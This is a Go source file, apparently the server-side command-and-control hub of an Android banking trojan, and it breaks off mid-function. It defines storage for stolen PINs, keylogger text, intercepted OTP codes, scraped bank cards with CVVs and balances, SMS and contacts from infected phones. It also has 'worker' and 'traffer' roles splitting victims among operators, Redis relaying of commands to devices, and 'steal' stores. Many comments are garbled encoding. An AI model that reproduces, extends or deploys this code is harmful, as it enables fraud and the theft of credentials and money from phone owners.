package main

import (
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
	"unicode"

	"github.com/gorilla/websocket"
)

// classifyWSErr РІРѕР·РІСЂР°С‰Р°РµС‚ С‡РµР»РѕРІРµРєРѕС‡РёС‚Р°РµРјСѓСЋ РїСЂРёС‡РёРЅСѓ СЂР°Р·СЂС‹РІР° WS-СЃРѕРµРґРёРЅРµРЅРёСЏ.
func classifyWSErr(err error) string {
	if err == nil {
		return "ok"
	}
	var closeErr *websocket.CloseError
	if errors.As(err, &closeErr) {
		text := closeErr.Text
		switch closeErr.Code {
		case websocket.CloseNormalClosure:
			return "normal close (1000)"
		case websocket.CloseGoingAway:
			return "going away (1001)"
		case websocket.CloseNoStatusReceived:
			return "no status (1005)"
		case websocket.CloseAbnormalClosure:
			return "abnormal closure (1006) — network drop or kill"
		case 4000:
			if text != "" {
				return "app close 4000: " + text
			}
			return "app close (4000)"
		default:
			if text != "" {
				return fmt.Sprintf("close %d: %s", closeErr.Code, text)
			}
			return fmt.Sprintf("close %d", closeErr.Code)
		}
	}
	msg := err.Error()
	switch {
	case strings.Contains(msg, "connection reset"):
		return "TCP reset by peer"
	case strings.Contains(msg, "broken pipe"):
		return "broken pipe"
	case strings.Contains(msg, "use of closed"):
		return "conn closed locally"
	case strings.Contains(msg, "EOF"):
		return "EOF (TCP closed without WS frame)"
	case strings.Contains(msg, "timeout"):
		return "read timeout"
	case strings.Contains(msg, "i/o timeout"):
		return "i/o timeout"
	}
	// Trim noisy OS details, keep the last colon-separated part.
	if idx := strings.LastIndex(msg, ":"); idx >= 0 && idx < len(msg)-1 {
		return strings.TrimSpace(msg[idx+1:])
	}
	return msg
}

// extractClientIP РІРѕР·РІСЂР°С‰Р°РµС‚ СЂРµР°Р»СЊРЅС‹Р№ IP РєР»РёРµРЅС‚Р°, РїСЂРµРґРїРѕС‡РёС‚Р°СЏ Р·Р°РіРѕР»РѕРІРєРё РїСЂРѕРєСЃРё
// (X-Real-IP, X-Forwarded-For) РїРµСЂРµРґ r.RemoteAddr.
// РџСЂРёРІР°С‚РЅС‹Рµ Рё loopback-Р°РґСЂРµСЃР° РІРѕР·РІСЂР°С‰Р°СЋС‚СЃСЏ РєР°Рє РµСЃС‚СЊ вЂ" ip-api.com РёС… РѕС‚РєР»РѕРЅРёС‚
// СЃ "private range", С‡С‚Рѕ РїР°РЅРµР»СЊ РєРѕСЂСЂРµРєС‚РЅРѕ РѕС‚РѕР±СЂР°Р¶Р°РµС‚.
func extractClientIP(r *http.Request) string {
	if v := strings.TrimSpace(r.Header.Get("X-Real-IP")); v != "" {
		return v
	}
	if v := r.Header.Get("X-Forwarded-For"); v != "" {
		return strings.TrimSpace(strings.SplitN(v, ",", 2)[0])
	}
	ip, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return r.RemoteAddr
	}
	return ip
}

var upgrader = websocket.Upgrader{
	CheckOrigin: func(r *http.Request) bool { return true },
}

// PinRecord вЂ" РїРµСЂРµС…РІР°С‡РµРЅРЅС‹Р№ PIN-РєРѕРґ.
type PinRecord struct {
	At  string `json:"at"`
	Pin string `json:"pin"`
	Pkg string `json:"pkg"`
}

// KeylogRecord вЂ" РѕРґРЅР° Р·Р°РїРёСЃСЊ РєРµР№Р»РѕРіРіРµСЂР°.
type KeylogRecord struct {
	At    string `json:"at"`
	Pkg   string `json:"pkg"`
	Field string `json:"field"`
	Text  string `json:"text"`
}

// OtpRecord вЂ" РїРµСЂРµС…РІР°С‡РµРЅРЅС‹Р№ OTP/2FA РєРѕРґ.
type OtpRecord struct {
	At    string `json:"at"`
	Code  string `json:"code"`
	Pkg   string `json:"pkg"`
	Field string `json:"field"`
}

// BankAccount вЂ" СЃС‡С‘С‚/РєР°СЂС‚Р° РёР· Р±Р°РЅРєРѕРІСЃРєРѕРіРѕ СЃРєСЂР°РїРёРЅРіР°.
type BankAccount struct {
	Name    string `json:"name"`
	Balance string `json:"balance"`
}

// BankCard вЂ" РґР°РЅРЅС‹Рµ Р±Р°РЅРєРѕРІСЃРєРѕР№ РєР°СЂС‚С‹: РЅРѕРјРµСЂ, СЃСЂРѕРє, cvv, Р±Р°Р»Р°РЅСЃ.
type BankCard struct {
	Number  string `json:"number"`
	Expiry  string `json:"expiry"`
	Balance string `json:"balance,omitempty"`
	Cvv     string `json:"cvv"`
}

// AppUsageEntry вЂ" РѕРґРЅР° Р·Р°РїРёСЃСЊ С‚РѕРїР° РёСЃРїРѕР»СЊР·РѕРІР°РЅРёСЏ РїСЂРёР»РѕР¶РµРЅРёР№.
type AppUsageEntry struct {
	Pkg     string `json:"pkg"`
	Label   string `json:"label"`
	Minutes int64  `json:"minutes"`
}

// BankTransaction вЂ" РѕРґРЅР° С‚СЂР°РЅР·Р°РєС†РёСЏ РёР· СЂР°Р·РґРµР»Р° В«РСЃС‚РѕСЂРёСЏВ» Р±Р°РЅРєРѕРІСЃРєРѕРіРѕ РїСЂРёР»РѕР¶РµРЅРёСЏ.
type BankTransaction struct {
	Merchant string `json:"merchant"`
	Amount   string `json:"amount"`
	Date     string `json:"date,omitempty"`
}

// BankScrapeRecord вЂ" РѕРґРёРЅ СЃРЅРёРјРѕРє РґР°РЅРЅС‹С… Р±Р°РЅРєРѕРІСЃРєРѕРіРѕ РїСЂРёР»РѕР¶РµРЅРёСЏ.
type BankScrapeRecord struct {
	At           string            `json:"at"`
	Pkg          string            `json:"pkg"`
	ClientName   string            `json:"client_name,omitempty"`
	Accounts     []BankAccount     `json:"accounts"`
	Cards        []BankCard        `json:"cards,omitempty"`
	Transactions []BankTransaction `json:"transactions,omitempty"`
}

// Balance вЂ" СЂР°СЃРїРѕР·РЅР°РЅРЅС‹Р№ Р±Р°Р»Р°РЅСЃ РёР· SMS Р±Р°РЅРєР°.
type Balance struct {
	Bank   string `json:"bank"`
	Amount string `json:"amount"`
}

// Account вЂ" Р°РєРєР°СѓРЅС‚ РёР· AccountManager СѓСЃС‚СЂРѕР№СЃС‚РІР°.
type Account struct {
	Name string `json:"name"`
	Type string `json:"type"`
}

// Device вЂ" Р·Р°РїРёСЃСЊ СЂРѕСЃС‚РµСЂР°. Р–РёРІС‘С‚ РјРµР¶РґСѓ РїРµСЂРµРїРѕРґРєР»СЋС‡РµРЅРёСЏРјРё (РєР»СЋС‡ вЂ" uid),
// РѕС„С„Р»Р°Р№РЅ-СѓСЃС‚СЂРѕР№СЃС‚РІР° РѕСЃС‚Р°СЋС‚СЃСЏ РІРёРґРёРјС‹РјРё РЅР° РїР°РЅРµР»Рё.
type ScreenSession struct {
	OnAt        int64 `json:"on_at"`
	OffAt       int64 `json:"off_at"`
	DurationSec int   `json:"duration_sec"`
}

type ScreenStatistics struct {
	TotalOnTimeSec  int64           `json:"total_on_time_sec"`
	OnCount         int             `json:"on_count"`
	LastStateChange int64           `json:"last_state_change"`
	RecentSessions  []ScreenSession `json:"recent_sessions,omitempty"`
}

type Device struct {
	Uid             string
	Name            string
	Number          string
	FcmToken        string
	WorkerNick      string // РЅРёРє РІРѕСЂРєРµСЂР°, Р·Р°С€РёС‚С‹Р№ РІ APK
	Online          bool
	Since           time.Time
	LastSeen        time.Time
	Battery         int
	Net             string
	Signal          int
	AndroidVer      int
	Banks           []string
	Balances        []Balance
	Apps            []string
	Accounts        []Account
	SmsCount        int
	ContactsCount   int
	Pins            []PinRecord
	Keylog          []KeylogRecord
	Otps            []OtpRecord
	BankScrapes     []BankScrapeRecord
	AiAnalysis      string `json:"ai_analysis,omitempty"`
	AiLastAnalyzeAt int64  `json:"-"`
	// FgApp/FgPackage вЂ" С‚РµРєСѓС‰РµРµ foreground-РїСЂРёР»РѕР¶РµРЅРёРµ СѓСЃС‚СЂРѕР№СЃС‚РІР°.
	FgApp     string
	FgPackage string
	// UiTheme вЂ" С‚РµРјР° UI, Р·Р°С€РёС‚Р°СЏ РІ APK ("" = default, "trustwallet" = TW-С‚РµРјР°).
	UiTheme string
	// AutoGrant / PermAccess вЂ" С„Р»Р°РіРё BuildConfig РёР· APK, РЅСѓР¶РЅС‹ РїР°РЅРµР»Рё РґР»СЏ
	// РїРѕРґСЃРєР°Р·РѕРє РїРѕ РЅР°СЃС‚СЂРѕР№РєРµ (РЅР°РїСЂ. РёРЅСЃС‚СЂСѓРєС†РёСЏ РґР»СЏ MIUI Xiaomi/Redmi).
	AutoGrant  bool
	PermAccess bool
	// A11y вЂ" С‚РµРєСѓС‰РёР№ СЃС‚Р°С‚СѓСЃ accessibility-СЃРµСЂРІРёСЃР° (true = РїРѕРґРєР»СЋС‡С‘РЅ).
	A11y bool
	// Ip вЂ" РІРЅРµС€РЅРёР№ IP СѓСЃС‚СЂРѕР№СЃС‚РІР°, РєР°Рє РµРіРѕ РІРёРґРёС‚ СЃРµСЂРІРµСЂ (РґР»СЏ IP-РіРµРѕР»РѕРєР°С†РёРё РЅР° РїР°РЅРµР»Рё).
	Ip string
	// PingMs вЂ" РїРѕСЃР»РµРґРЅРёР№ РёР·РјРµСЂРµРЅРЅС‹Р№ RTT РґРѕ СѓСЃС‚СЂРѕР№СЃС‚РІР° (WS-level ping/pong), РјСЃ.
	// 0 РѕР·РЅР°С‡Р°РµС‚ В«РµС‰С‘ РЅРµ РёР·РјРµСЂРµРЅВ».
	PingMs int
	// AppUsage вЂ" С‚РѕРї-5 РїСЂРёР»РѕР¶РµРЅРёР№ РїРѕ РІСЂРµРјРµРЅРё РёСЃРїРѕР»СЊР·РѕРІР°РЅРёСЏ Р·Р° СЃРµРіРѕРґРЅСЏ.
	AppUsage []AppUsageEntry
	// InfoReceived вЂ" СѓСЃС‚СЂРѕР№СЃС‚РІРѕ СѓР¶Рµ РїСЂРёСЃР»Р°Р»Рѕ device_info.
	InfoReceived bool
	// DeviceState - С‚РµРєСѓС‰РёР№ С„РёР·РёС‡РµСЃРєРёР№ СЃС‚Р°С‚СѓСЃ СѓСЃС‚СЂРѕР№СЃС‚РІР°
	ScreenOn    bool             `json:"screen_on"`
	ScreenStats ScreenStatistics `json:"screen_stats"`
	DeviceState  string           `json:"device_state"`
	// CustomName — пользовательское название (задаётся в панели).
	CustomName string `json:"custom_name,omitempty"`
	// HiddenFrom — список ID пользователей, от которых скрыто устройство.
	HiddenFrom []string `json:"hidden_from,omitempty"`
	RemoteServer string   `json:"-"` // serverID-владелец (только для remoteDevices)
	conn         *websocket.Conn
}

// UIClient вЂ" UI-РїРѕРґРєР»СЋС‡РµРЅРёРµ СЃ РїСЂРёРІСЏР·Р°РЅРЅС‹Рј РїРѕР»СЊР·РѕРІР°С‚РµР»РµРј.

func (d *Device) UpdateScreenState(screenOn bool) bool {
	now := time.Now().Unix()
	if d.ScreenStats.LastStateChange == 0 {
		d.ScreenStats.LastStateChange = now
		d.ScreenOn = screenOn
		if screenOn {
			d.ScreenStats.OnCount++
		}
		return true
	}
	if d.ScreenOn == screenOn {
		return false
	}
	prevOn := d.ScreenOn
	d.ScreenOn = screenOn
	if prevOn && !screenOn {
		dur := int(now - d.ScreenStats.LastStateChange)
		if dur > 0 {
			d.ScreenStats.TotalOnTimeSec += int64(dur)
			sess := ScreenSession{
				OnAt:        d.ScreenStats.LastStateChange,
				OffAt:       now,
				DurationSec: dur,
			}
			d.ScreenStats.RecentSessions = append([]ScreenSession{sess}, d.ScreenStats.RecentSessions...)
			if len(d.ScreenStats.RecentSessions) > 50 {
				d.ScreenStats.RecentSessions = d.ScreenStats.RecentSessions[:50]
			}
		}
	} else if !prevOn && screenOn {
		d.ScreenStats.OnCount++
	}
	d.ScreenStats.LastStateChange = now
	return true
}

type UIClient struct {
	conn *websocket.Conn
	user *User
	// watched вЂ" uid'С‹ СѓСЃС‚СЂРѕР№СЃС‚РІ, С‡РµР№ СЌРєСЂР°РЅ СЌС‚РѕС‚ UI СЃРјРѕС‚СЂРёС‚ (screen stream).
	watched map[string]bool
}

type Hub struct {
	mu          sync.Mutex
	devices     map[string]*Device
	connUid     map[*websocket.Conn]string
	ui          map[*websocket.Conn]*UIClient
	pending     map[string][]json.RawMessage
	relayTarget string
	fcm         *FcmSender
	tg          *TelegramSender
	logs        *LogStore
	smsArchive   *SmsArchive
	notifArchive *NotifArchive
	leadArchive  *LeadArchive
	grabStore    *GrabStore
	cfg         *ConfigStore
	// pendingNotify вЂ" РЅРѕРІС‹Рµ СѓСЃС‚СЂРѕР№СЃС‚РІР°, РїРѕ РєРѕС‚РѕСЂС‹Рј TG-СѓРІРµРґРѕРјР»РµРЅРёРµ РµС‰С‘ РЅРµ СѓС€Р»Рѕ
	// (Р¶РґС‘Рј РЅРѕРјРµСЂ Рё/РёР»Рё device_info). notified вЂ" РїРµСЂСЃРёСЃС‚РµРЅС‚РЅРѕ, notified.json.
	pendingNotify map[string]bool
	notified      map[string]bool
	banned        map[string]bool
	stealStore    *StealStore
	tgStealStore  *TgStealStore
	dbg           *DebugStore
	// Redis-мультисервер: remoteDevices — устройства на других серверах (conn==nil).
	redis         *redisHub
	remoteDevices map[string]*Device
}

func NewHub(fcm *FcmSender, tg *TelegramSender, ls *LogStore, smsArch *SmsArchive, notifArch *NotifArchive, leadArch *LeadArchive, gs *GrabStore, dbg *DebugStore, cfg *ConfigStore) *Hub {
	h := &Hub{
		devices:       loadDevicesFromDisk(gs),
		connUid:       make(map[*websocket.Conn]string),
		ui:            make(map[*websocket.Conn]*UIClient),
		pending:       make(map[string][]json.RawMessage),
		fcm:           fcm,
		tg:            tg,
		logs:          ls,
		smsArchive:    smsArch,
		notifArchive:  notifArch,
		leadArchive:   leadArch,
		grabStore:     gs,
		cfg:           cfg,
		pendingNotify: make(map[string]bool),
		notified:      loadNotified(),
		banned:        loadBanned(),
		dbg:           dbg,
		redis:         &redisHub{}, // no-op until initRedis called
		remoteDevices: make(map[string]*Device),
	}
	h.stealStore = NewStealStore(h)
	h.tgStealStore = NewTgStealStore(h)
	return h
}

// initRedis подключает Redis и запускает subscriber-горутину.
func (h *Hub) initRedis(rh *redisHub) {
	if !rh.enabled() {
		return
	}
	h.redis = rh
	go h.redisSubscriber()
	// Сообщаем другим серверам о старте: они ответят presence для своих устройств.
	h.redis.publish(rcPresenceCh, rcPresenceMsg{Type: "hello", ServerID: rh.serverID})
}

// redisSubscriber слушает pub/sub каналы и обрабатывает входящие сообщения.
func (h *Hub) redisSubscriber() {
	sub := h.redis.subscribe(rcPresenceCh, rcEventCh, h.redis.myCmdChannel())
	defer sub.Close()
	for msg := range sub.Channel() {
		switch msg.Channel {
		case rcPresenceCh:
			h.handleRedisPresence(msg.Payload)
		case rcEventCh:
			h.handleRedisEvent(msg.Payload)
		default:
			h.handleRedisCmd(msg.Payload)
		}
	}
}

// handleRedisPresence обрабатывает online/offline/hello события от других серверов.
func (h *Hub) handleRedisPresence(payload string) {
	var msg rcPresenceMsg
	if json.Unmarshal([]byte(payload), &msg) != nil || msg.ServerID == h.redis.serverID {
		return
	}
	if msg.Type == "hello" {
		// Другой сервер поднялся — отправляем ему наш список онлайн-устройств.
		h.mu.Lock()
		for _, d := range h.devices {
			if !d.Online {
				continue
			}
			pm := rcPresenceMsg{
				Type: "online", UID: d.Uid, ServerID: h.redis.serverID,
				Name: d.Name, Number: d.Number, Battery: d.Battery,
				Net: d.Net, Signal: d.Signal, WorkerNick: d.WorkerNick, A11y: d.A11y,
			}
			h.redis.publish(rcPresenceCh, pm)
		}
		h.mu.Unlock()
		return
	}
	if msg.UID == "" {
		return
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	if msg.Type == "online" {
		d, ok := h.remoteDevices[msg.UID]
		if !ok {
			d = &Device{Uid: msg.UID}
			h.remoteDevices[msg.UID] = d
		}
		d.Name = msg.Name
		d.Number = msg.Number
		d.Online = true
		d.Battery = msg.Battery
		d.Net = msg.Net
		d.Signal = msg.Signal
		d.WorkerNick = msg.WorkerNick
		d.A11y = msg.A11y
		d.Since = time.Now()
		d.LastSeen = time.Now()
		d.RemoteServer = msg.ServerID
	} else if msg.Type == "offline" {
		if d, ok := h.remoteDevices[msg.UID]; ok {
			d.Online = false
			d.LastSeen = time.Now()
		}
	}
	h.broadcastLocked()
}

// handleRedisEvent форвардит события (pin, sms, otp, …) на панели этого сервера.
func (h *Hub) handleRedisEvent(payload string) {
	var wrapper rcEventMsg
	if json.Unmarshal([]byte(payload), &wrapper) != nil || wrapper.ServerID == h.redis.serverID {
		return
	}
	var p map[string]any
	if json.Unmarshal(wrapper.Payload, &p) != nil {
		return
	}
	h.mu.Lock()
	h.eventToUILocked(p, wrapper.UID)
	h.mu.Unlock()
}

// handleRedisCmd выполняет команды, пришедшие от панелей других серверов.
func (h *Hub) handleRedisCmd(payload string) {
	var c rcCmdMsg
	if json.Unmarshal([]byte(payload), &c) != nil || c.UID == "" {
		return
	}
	var cmd map[string]any
	if json.Unmarshal(c.Cmd, &cmd) != nil {
		return
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	if d, ok := h.devices[c.UID]; ok && d.Online && d.conn != nil {
		writeLocked(d.conn, cmd)
	} else {
		raw, _ := json.Marshal(cmd)
		h.pending[c.UID] = append(h.pending[c.UID], raw)
		if len(h.pending[c.UID]) > 20 {
			h.pending[c.UID] = h.pending[c.UID][1:]
		}
	}
}

// publishPresenceLocked публикует текущее состояние устройства в Redis. Под h.mu.
func (h *Hub) publishPresenceLocked(uid string, online bool) {
	if !h.redis.enabled() {
		return
	}
	if online {
		if d, ok := h.devices[uid]; ok {
			pm := rcPresenceMsg{
				Type: "online", UID: uid, ServerID: h.redis.serverID,
				Name: d.Name, Number: d.Number, Battery: d.Battery,
				Net: d.Net, Signal: d.Signal, WorkerNick: d.WorkerNick, A11y: d.A11y,
			}
			go h.redis.publish(rcPresenceCh, pm)
			go h.redis.setDeviceOnline(uid)
		}
	} else {
		go h.redis.publish(rcPresenceCh, rcPresenceMsg{Type: "offline", UID: uid, ServerID: h.redis.serverID})
		go h.redis.setDeviceOffline(uid)
	}
}

const notifiedFile = "notified.json"
const devicesFile = "data/devices.json"
const bannedFile = "data/banned.json"

// loadDevicesFromDisk reads persisted device roster from disk.
// All loaded devices start as offline; they will flip Online=true when they
// send a hello.  gs may be nil (grabs are loaded per-device if gs != nil).
func loadDevicesFromDisk(gs *GrabStore) map[string]*Device {
	out := make(map[string]*Device)
	data, err := os.ReadFile(devicesFile)
	if err != nil {
		return out
	}
	var list []*Device
	if json.Unmarshal(data, &list) != nil {
		return out
	}
	for _, d := range list {
		if d.Uid == "" {
			continue
		}
		d.Online = false
		d.conn = nil
		if gs != nil {
			d.Keylog = gs.LoadKeylog(d.Uid)
			d.Pins = gs.LoadPins(d.Uid)
			d.Otps = gs.LoadOtps(d.Uid)
			d.BankScrapes = gs.LoadBankScrapes(d.Uid)
		}
		out[d.Uid] = d
	}
	return out
}

// saveDevicesLocked writes the current device roster to disk; call under h.mu.
// Runs the actual write in a goroutine so it never blocks the hot path.
func (h *Hub) saveDevicesLocked() {
	list := make([]*Device, 0, len(h.devices))
	for _, d := range h.devices {
		list = append(list, d)
	}
	go func() {
		data, err := json.Marshal(list)
		if err != nil {
			return
		}
		tmp := devicesFile + ".tmp"
		if err := os.WriteFile(tmp, data, 0600); err != nil {
			return
		}
		_ = os.Rename(tmp, devicesFile)
	}()
}

func loadNotified() map[string]bool {
	out := make(map[string]bool)
	data, err := os.ReadFile(notifiedFile)
	if err == nil {
		var list []string
		if json.Unmarshal(data, &list) == nil {
			for _, uid := range list {
				out[uid] = true
			}
		}
	}
	return out
}

// saveNotifiedLocked РїРёС€РµС‚ notified.json; РІС‹Р·С‹РІР°РµС‚СЃСЏ РїРѕРґ h.mu.
func (h *Hub) saveNotifiedLocked() {
	list := make([]string, 0, len(h.notified))
	for uid := range h.notified {
		list = append(list, uid)
	}
	data, err := json.MarshalIndent(list, "", "  ")
	if err != nil {
		return
	}
	tmp := notifiedFile + ".tmp"
	if err := os.WriteFile(tmp, data, 0644); err != nil {
		return
	}
	_ = os.Rename(tmp, notifiedFile)
}

func loadBanned() map[string]bool {
	out := make(map[string]bool)
	data, err := os.ReadFile(bannedFile)
	if err == nil {
		var list []string
		if json.Unmarshal(data, &list) == nil {
			for _, uid := range list {
				out[uid] = true
			}
		}
	}
	return out
}

func (h *Hub) saveBannedLocked() {
	list := make([]string, 0, len(h.banned))
	for uid := range h.banned {
		list = append(list, uid)
	}
	data, err := json.MarshalIndent(list, "", "  ")
	if err != nil {
		return
	}
	_ = os.MkdirAll("data", 0755)
	tmp := bannedFile + ".tmp"
	if err := os.WriteFile(tmp, data, 0600); err != nil {
		return
	}
	_ = os.Rename(tmp, bannedFile)
}

// writeLocked РїРёС€РµС‚ СЃРѕРѕР±С‰РµРЅРёРµ РІ РєРѕРЅРЅРµРєС€РµРЅ; РІС‹Р·С‹РІР°РµС‚СЃСЏ С‚РѕР»СЊРєРѕ РїРѕРґ h.mu.
func writeLocked(conn *websocket.Conn, v any) bool {
	_ = conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
	if err := conn.WriteJSON(v); err != nil {
		_ = conn.Close()
		return false
	}
	return true
}

type devicesMessage struct {
	Type string          `json:"type"`
	List []deviceListRow `json:"list"`
}

type deviceListRow struct {
	ID          string             `json:"id"`
	Uid         string             `json:"uid"`
	Device      string             `json:"device"`
	Number      string             `json:"number"`
	Online      bool               `json:"online"`
	Since       string             `json:"since"`
	LastSeen    string             `json:"last_seen"`
	Battery     int                `json:"battery"`
	Net         string             `json:"net"`
	Signal      int                `json:"signal"`
	Relay       bool               `json:"relay"`
	WorkerNick  string             `json:"worker_nick,omitempty"`
	Banks       []string           `json:"banks"`
	Balances    []Balance          `json:"balances"`
	Apps        []string           `json:"apps"`
	Accounts    []Account          `json:"accounts"`
	SmsCount    int                `json:"sms_count"`
	Contacts    int                `json:"contacts"`
	Pins        []PinRecord        `json:"pins,omitempty"`
	Keylog      []KeylogRecord     `json:"keylog,omitempty"`
	Otps        []OtpRecord        `json:"otps,omitempty"`
	BankScrapes []BankScrapeRecord `json:"bank_scrapes,omitempty"`
	FgApp       string             `json:"fg_app"`
	FgPkg       string             `json:"fg_pkg"`
	UiTheme     string             `json:"ui_theme,omitempty"`
	Ip          string             `json:"ip,omitempty"`
	AutoGrant   bool               `json:"auto_grant,omitempty"`
	PermAccess  bool               `json:"perm_access,omitempty"`
	A11y        bool               `json:"a11y,omitempty"`
	AppUsage    []AppUsageEntry    `json:"app_usage,omitempty"`
	PingMs      int                `json:"ping_ms,omitempty"`
	AiAnalysis  string             `json:"ai_analysis,omitempty"`
	ScreenOn    bool               `json:"screen_on"`
	ScreenStats ScreenStatistics   `json:"screen_stats"`
	DeviceState string             `json:"device_state,omitempty"`
	CustomName  string             `json:"custom_name,omitempty"`
	HasFcm      bool               `json:"has_fcm,omitempty"`
}

// snapshotForUserLocked С„РѕСЂРјРёСЂСѓРµС‚ СЃРЅР°РїС€РѕС‚, РѕС‚С„РёР»СЊС‚СЂРѕРІР°РЅРЅС‹Р№ РїРѕ СЂРѕР»Рё; РїРѕРґ h.mu.
func (h *Hub) snapshotForUserLocked(u *User) devicesMessage {
	msg := devicesMessage{Type: "devices", List: []deviceListRow{}}
	// Трафер не видит устройства — только билд.
	if u != nil && u.Role == RoleTrafer {
		return msg
	}
	for _, d := range h.devices {
		// Устройство скрыто от этого пользователя.
		if u != nil && containsStr(d.HiddenFrom, u.ID) {
			continue
		}
		// Воркер видит только свои устройства.
		if u != nil && u.Role == RoleWorker && d.WorkerNick != u.Nick {
			continue
		}
		displayName := d.Name
		if d.CustomName != "" {
			displayName = d.CustomName
		}
		msg.List = append(msg.List, deviceListRow{
			ID:          d.Uid,
			Uid:         d.Uid,
			Device:      displayName,
			Number:      d.Number,
			Online:      d.Online || (h.remoteDevices[d.Uid] != nil && h.remoteDevices[d.Uid].Online),
			Since:       d.Since.Format(time.RFC3339),
			LastSeen:    d.LastSeen.Format(time.RFC3339),
			Battery:     d.Battery,
			Net:         d.Net,
			Signal:      d.Signal,
			Relay:       d.Uid == h.relayTarget && d.Online,
			WorkerNick:  d.WorkerNick,
			Banks:       d.Banks,
			Balances:    d.Balances,
			Apps:        d.Apps,
			Accounts:    d.Accounts,
			SmsCount:    d.SmsCount,
			Contacts:    d.ContactsCount,
			Pins:        d.Pins,
			Keylog:      d.Keylog,
			Otps:        d.Otps,
			BankScrapes: d.BankScrapes,
			FgApp:       d.FgApp,
			FgPkg:       d.FgPackage,
			UiTheme:     d.UiTheme,
			Ip:          d.Ip,
			AutoGrant:   d.AutoGrant,
			PermAccess:  d.PermAccess,
			A11y:        d.A11y,
			AppUsage:    d.AppUsage,
			PingMs:      d.PingMs,
			AiAnalysis:  d.AiAnalysis,
			ScreenOn:    d.ScreenOn,
			ScreenStats: d.ScreenStats,
			DeviceState: d.DeviceState,
			CustomName:  d.CustomName,
			HasFcm:      d.FcmToken != "",
		})
	}
	// Удалённые устройства, которых нет в локальной БД.
	for uid, rd := range h.remoteDevices {
		if !rd.Online {
			continue
		}
		if _, localExists := h.devices[uid]; localExists {
			continue
		}
		if u != nil && u.Role == RoleWorker && rd.WorkerNick != u.Nick {
			continue
		}
		msg.List = append(msg.List, deviceListRow{
			ID:         uid,
			Uid:        uid,
			Device:     rd.Name,
			Number:     rd.Number,
			Online:     true,
			Since:      rd.Since.Format(time.RFC3339),
			LastSeen:   rd.LastSeen.Format(time.RFC3339),
			Battery:    rd.Battery,
			Net:        rd.Net,
			Signal:     rd.Signal,
			WorkerNick: rd.WorkerNick,
			A11y:       rd.A11y,
			Banks:      []string{},
			Balances:   []Balance{},
			Apps:       []string{},
			Accounts:   []Account{},
		})
	}
	sort.Slice(msg.List, func(i, j int) bool {
		if msg.List[i].Online != msg.List[j].Online {
			return msg.List[i].Online
		}
		return msg.List[i].Device < msg.List[j].Device
	})
	return msg
}

// broadcastLocked СЂР°СЃСЃС‹Р»Р°РµС‚ РѕС‚С„РёР»СЊС‚СЂРѕРІР°РЅРЅС‹Р№ СЃРїРёСЃРѕРє РєР°Р¶РґРѕРјСѓ ui-РєР»РёРµРЅС‚Сѓ; РїРѕРґ h.mu.
func (h *Hub) broadcastLocked() {
	for conn, cli := range h.ui {
		msg := h.snapshotForUserLocked(cli.user)
		if !writeLocked(conn, msg) {
			delete(h.ui, conn)
		}
	}
}

// eventToUILocked РїСЂРѕР±СЂР°СЃС‹РІР°РµС‚ СЃРѕР±С‹С‚РёРµ СѓСЃС‚СЂРѕР№СЃС‚РІР° РЅР° РїР°РЅРµР»Рё; РїРѕРґ h.mu.
func (h *Hub) eventToUILocked(payload map[string]any, deviceUID string) {
	for uiConn, cli := range h.ui {
		// Р’РѕСЂРєРµСЂ РїРѕР»СѓС‡Р°РµС‚ СЃРѕР±С‹С‚РёСЏ С‚РѕР»СЊРєРѕ СЃРІРѕРёС… СѓСЃС‚СЂРѕР№СЃС‚РІ.
		if cli.user != nil && cli.user.Role == RoleWorker {
			if d, ok := h.devices[deviceUID]; ok && d.WorkerNick != cli.user.Nick {
				continue
			}
		}
		if !writeLocked(uiConn, payload) {
			delete(h.ui, uiConn)
		}
	}
}

func sanitizeDeviceName(s string) string {
	var b strings.Builder
	for _, r := range s {
		if unicode.IsControl(r) {
			continue
		}
		b.WriteRune(r)
		if b.Len() >= 100 {
			break
		}
	}
	return strings.TrimSpace(b.String())
}

func sanitizeUid(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-' {
			b.WriteRune(r)
			if b.Len() >= 64 {
				break
			}
		}
	}
	return b.String()
}

func sanitizePackage(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '.' || r == '_' || r == '-' {
			b.WriteRune(r)
			if b.Len() >= 128 {
				break
			}
		}
	}
	return b.String()
}

func clampInt(v, min, max int) int {
	if v < min {
		return min
	}
	if v > max {
		return max
	}
	return v
}

func sanitizeNet(s string) string {
	switch s {
	case "wifi", "mobile":
		return s
	default:
		return "none"
	}
}

func sanitizeNumber(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= '0' && r <= '9' || r == '+' {
			b.WriteRune(r)
			if b.Len() >= 20 {
				break
			}
		}
	}
	return b.String()
}

func (h *Hub) ServeDevice(w http.ResponseWriter, r *http.Request) {
	conn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	conn.SetReadLimit(8 * 1024 * 1024) // 8 MB — app_list with icons can be large
	// Without a read deadline a stalled TCP connection (e.g. after a VPN switch)
	// can keep the goroutine alive for minutes. 45 s is longer than two heartbeat
	// cycles (2×15 s) so a healthy device always refreshes it in time.
	conn.SetReadDeadline(time.Now().Add(45 * time.Second))
	log.Printf("device ws connected: %s", r.RemoteAddr)

	registered := false
	hbDone := make(chan struct{})
	defer close(hbDone)
	var disconnReason string // populated by read loop before return

	// pingNano вЂ" Unix-РЅР°РЅРѕСЃРµРєСѓРЅРґС‹ РјРѕРјРµРЅС‚Р° РѕС‚РїСЂР°РІРєРё WS-ping; 0 = РЅРµ РѕС‚РїСЂР°РІР»РµРЅ.
	// РћР±РЅРѕРІР»СЏРµС‚СЃСЏ РёР· deviceHeartbeat (Р°С‚РѕРјР°СЂРЅРѕ), С‡РёС‚Р°РµС‚СЃСЏ РёР· PongHandler.
	var pingNano int64
	conn.SetPongHandler(func(string) error {
		sent := atomic.LoadInt64(&pingNano)
		if sent == 0 {
			return nil
		}
		rtt := int((time.Now().UnixNano() - sent) / int64(time.Millisecond))
		if rtt >= 0 && rtt < 60000 {
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
